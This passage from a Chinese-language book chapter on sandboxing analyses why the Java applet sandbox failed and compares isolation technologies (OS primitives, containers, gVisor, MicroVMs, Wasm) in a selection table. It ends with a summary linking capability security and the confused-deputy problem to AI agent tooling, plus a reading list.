**根因一：边界与不可信代码同进程同地址空间。** Applet 沙箱是运行在 JVM 进程内部的一段 Java 代码，同一进程里还有为解析图像、字体、ZIP、音频而写的巨量 native 代码。攻击者只需一次越界写就能在**边界内部**取得任意读写，再改写沙箱自己的数据结构——这是语言运行时一族最坏的实现形态：运行时被攻破等于同进程内一个库被攻破。浏览器同期给出的答案方向相反：把不可信内容搬进另一个进程。

**根因二：检查靠栈遍历，是环境权限的教科书实现。** `SecurityManager.checkPermission` 依赖遍历调用栈上所有帧的 `AccessControlContext`（任一帧缺权限即拒绝），再配合 `doPrivileged` 中断遍历。后果是权限检查分散在业务代码任意位置、是否检查由被检查者自己决定（完全仲裁不成立），而 `doPrivileged` 恰好是代理人用自己的授权替调用者做事的语法糖——它不是有 bug，它是把困惑的代理人写进了 API。

**根因三：签名有效即全权，把最难的判断当成边界本身。** 证书被滥用或签发流程被攻破，边界就整体消失；而签发方判断的只是「我是否信任这段代码的作者」，这不受任何机制保证——等于把 1.1 节不可判定的问题换个地方存放：不判定代码行为，改判定作者，然后赋予全部权限。

**修复不是补丁，是搬家。** 不可信内容进独立进程（2008 年起 Chrome 在 Windows 用受限令牌加 Job Object，在 Linux 用 `seccomp(2)` 与命名空间），域之间进独立进程（Site Isolation，Chrome 63，2018 年 1 月），进程内部再叠 V8 堆沙箱；Java 侧则放弃了在进程内构建安全边界这件事本身。

**启示是三条正在被复刻的错误**：把 Agent 进程里 `import` 进来的工具或插件当成有边界的组件；靠环境变量与进程凭证提供授权、由模型生成的参数决定访问目标；认为「这个 MCP Server 是官方发布的所以全权」。Applet 花二十一年与数千个漏洞换来的结论，值得默写一遍：**边界的强度不会超过它与不可信代码共享的东西。**

## 架构权衡与选型建议

落到操作上是一句话：先定多租户关系，再选家族，最后按四维补配置。

| 家族 | 边界强度（逃逸需攻破什么） | 兼容性 | 密度 / 每实例开销 | 冷启动 | 什么时候用 | 什么时候不要用 |
| --- | --- | --- | --- | --- | --- | --- |
| ① OS 原语（`bwrap`/`nsjail`/Seatbelt） | 弱：宿主机内核即 TCB | 最高，本机可跑即可跑 | 最高；MB 级 | 亚毫秒～毫秒 | 本地跑自己或半可信代码；防误操作；桌面应用收权 | 直接执行客户上传代码；跑在挂了生产凭证的机器上 |
| ② 容器（OCI / `runc`） | 弱（默认配置）：同一内核 | 高，生态最好 | 高；数十 MB | 数十～数百毫秒 | 环境一致性、CI/CD、内部服务隔离 | 把容器当租户边界；同宿主机放生产凭证与 IMDS |
| ③ 用户态内核（gVisor） | 中：需攻破 Sentry | 中，有语义缺口 | 中 | 数百毫秒 | 多租户容器但不愿上 VM；要中等强度又保留容器接口 | 依赖冷门 `ioctl`、内核特性或 GPU 全功能 |
| ④ MicroVM（Firecracker / Kata） | 强：两段独立利用 | 中高（需 Guest 内核配合） | 中低；Guest 内核加数百 MB | 官方 <125 ms；受镜像与调度影响 | 不可信多租户、代码解释器、SaaS 执行客户代码 | 单机十万级短实例；要求同进程共享解释器状态 |
| ⑤ 语言运行时（Wasm / V8 Isolate） | 中：运行时缺陷即退化到同进程 | 低：须编译到 target | 极高 | 微秒～毫秒 | 插件系统、边缘函数、超高密度短任务 | 需要任意 shell、`fork`、原生二进制或完整 POSIX |

四条建议：**不要指望任何单层**——MicroVM 提供硬件边界，VMM 自身用 seccomp 与命名空间收窄（Firecracker 的 jailer），Guest 里再跑容器，出口由边界外的 egress 代理仲裁（纵深防御主责第 2 章）；**兼容性诉求要显式**——「要跑任意 Docker 镜像」是决定 TCB 大小的强声明；**配置态度不能弥补结构**——只加 cgroup 与 `no-new-privileges` 的容器不是安全边界，而一个只导入三个 WASI 接口的实例可能比裸跑千余项系统调用白名单更稳；**立项时同时写遏制预算与证明清单**——允许失败的半径与必须留证的事件，只写前一项的系统事后一定交不出东西。

## 本章小结

- 静态分析要判定的语义性质按 Rice 定理不可判定；沙箱把不可判定的**预测**问题换成可判定的**授权匹配**问题，判定发生在每个资源引用点上。AI 生成代码让这套结论变成日常成本：文本随机性使特征类防护失效，Agent 让数据获得修改控制流的通道。
- 隔离光谱是全书坐标系，核心定律是「共享越多 → 越快越密越弱」；边界强度是结构量，等于沙箱到宿主机之间必须独立攻破的工件集合。
- 授权范式在转移：POLP 要求此刻权限最小，POLA 要求**不存在不需要传递的权限**；困惑的代理人（打印机 → MCP 工具）的根因是两个主体的授权被混用，根治办法是让授权成为可传递、可衰减的能力句柄（Landlock / WASI / 占位符令牌）。
- 沙箱有两维使命：遏制（前瞻、概率性、可回归测试）与证明（可记录、可回放、可验证、可形式化）；强隔离不自动产生证据，反而把观测点挤出边界，Agent 归因要求把决策链而非进程当审计单位。演进史三条规律：单原语不是边界；进程是最便宜的强边界但不隔离微架构状态；被抛弃的从来是边界画错位置。
- **下一章预告**：本章论证了边界必须存在，但边界该按什么对象划、要挡住谁、什么算被攻破，属于方法论问题。第 2 章从经典威胁模型讲到 AI Agent 时代的新威胁（间接提示词注入、被投毒的 MCP Server、模型自主探测），并给出攻击面分层与四类核心失效模式的建模方法。

## 延伸阅读

- Rice, H. G. (1953). *Classes of Recursively Enumerable Sets and Their Decision Problems*, Trans. AMS 74(2), 358–366。定理的准确表述与「非平凡」的定义，理解为什么安全性质必然不可判定。
- Saltzer, J. H. & Schroeder, M. D. (1975). *The Protection of Information in Computer Systems*, Proc. IEEE 63(9)。重点读最小权限、完全仲裁、妥协记录三节。
- Hardy, N. (1988). *The Confused Deputy: (or why capabilities might have been invented)*, ACM SIGOPS Operating Systems Review 22(4), 36–38。很短，值得逐句读，它给出的构造性例子比任何现代论文都清楚。
- Miller, M. S. 关于能力安全与 POLA 的文章集（*Use-Case Capabilities*、*The Ode to Capability*）。读环境权限为什么是结构性缺陷，以及能力系统的撤销为何比 ACL 难。
- Agache, A. et al. (2020). *Firecracker: Lightweight Virtualization for Serverless Applications*, NSDI。读它为何删掉设备模型、为何把 VMM 也关进 seccomp，以及官方开销数字的测量条件。
- `namespaces(7)` man page 与 bubblewrap 仓库 README 的 Security 一节：1.6 节系统调用序列的权威出处。
